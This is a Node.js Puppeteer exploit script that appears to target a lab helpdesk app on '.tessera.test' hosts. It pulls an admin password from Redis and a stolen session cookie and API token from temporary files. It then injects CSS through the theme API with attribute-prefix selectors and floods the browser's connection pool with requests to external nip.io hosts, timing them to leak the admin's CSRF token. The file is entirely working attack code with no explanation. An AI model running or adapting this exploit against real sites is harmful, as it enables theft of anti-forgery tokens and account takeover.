const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
const HELPDESK = 'http://helpdesk.tessera.test';
const FILES = 'http://files.tessera.test:8081';
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
const customerSid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];
const ips = fs.readFileSync('/tmp/olt-public-ips.txt', 'utf8').trim().split('\n');
const origins = Array.from({ length: 44 }, (_, i) => `http://${i.toString(36)}-${ips[i % 2].replaceAll('.', '-')}.nip.io`);
const probe = `http://a-${ips[0].replaceAll('.', '-')}.nip.io/status/204`;
const sentinel = `http://z-${ips[0].replaceAll('.', '-')}.nip.io/status/204`;

function apiTheme(value) {
  return new Promise((resolve, reject) => {
    const req = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json' } }, res => { res.resume(); res.on('end', resolve); });
    req.on('error', reject); req.end(JSON.stringify({ primary: value }));
  });
}
function cssFor(prefix) {
  let css = 'red;';
  for (let c = 1; c < 16; c++) {
    const urls = Array.from({ length: c }, (_, i) => `url(?${i.toString(16)})`).join(',');
    css += `&:has([value^="${prefix}${c.toString(16)}"]){background:${urls}`;
  }
  if (css.length > 2048) throw new Error(`CSS too long: ${css.length}`);
  return css;
}
(async () => {
  const browser = await puppeteer.launch({ executablePath: '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage();
  await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin'); await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  const csrf = await admin.$eval('meta[name=csrf-token]', e => e.content);
  await admin.setCookie({ name: 'tessera_sid', value: customerSid, domain: '.tessera.test', path: '/theme.css', url: FILES + '/' });
  const attacker = await browser.newPage(); await attacker.goto(FILES + '/');
  attacker.on('console', m => console.log('PAGE', m.text()));
  await apiTheme(cssFor(''));
  console.log('Expected count:', parseInt(csrf[0], 16), 'CSRF prefix:', csrf.slice(0, 4), 'Origins:', origins.length);
  const result = await attacker.evaluate(async ({ origins, probe, sentinel, settings }) => {
    const sleep = ms => new Promise(r => setTimeout(r, ms));
    const blockers = [];
    function block(url) { const c = new AbortController(); blockers.push(c); fetch(url, { mode: 'no-cors', signal: c.signal }).catch(() => {}); return c; }
    function image(url, done) { return new Promise(resolve => { const i = new Image(); i.onload = i.onerror = () => { if (done) window.sentinelDone = true; resolve(); }; i.src = url; }); }
    let n = 0;
    for (let i = 0; i < 43; i++) for (let j = 0; j < 6 && n < 255; j++, n++) block(`${origins[i]}/delay/10?i=${n}`);
    window.refresh = setInterval(() => {
      for (let i = 0; i < 43; i++) for (let j = 0; j < 6; j++) block(`${origins[i]}/delay/10?r=${Date.now()}-${i}-${j}`);
    }, 8000);
    console.log('Filled blockers', n);
    await sleep(2500);
    const target = window.open(settings, 'target');
    await sleep(100);
    const last = block(`${origins[43]}/delay/10?last=1`);
    window.sentinelDone = false; image(`${sentinel}?x=${Date.now()}`, true);
    await sleep(1000);
    const start = performance.now(); last.abort();
    let count = 0;
    for (; count < 20 && !window.sentinelDone; count++) await image(`${probe}?n=${count}&t=${Date.now()}`);
    const elapsed = Math.round(performance.now() - start);
    clearInterval(window.refresh);
    for (const controller of blockers) controller.abort();
    target.close();
    return { count, done: window.sentinelDone, elapsed };
  }, { origins, probe, sentinel, settings: HELPDESK + '/settings' });
  console.log('RESULT', result);
  await browser.close();
})();
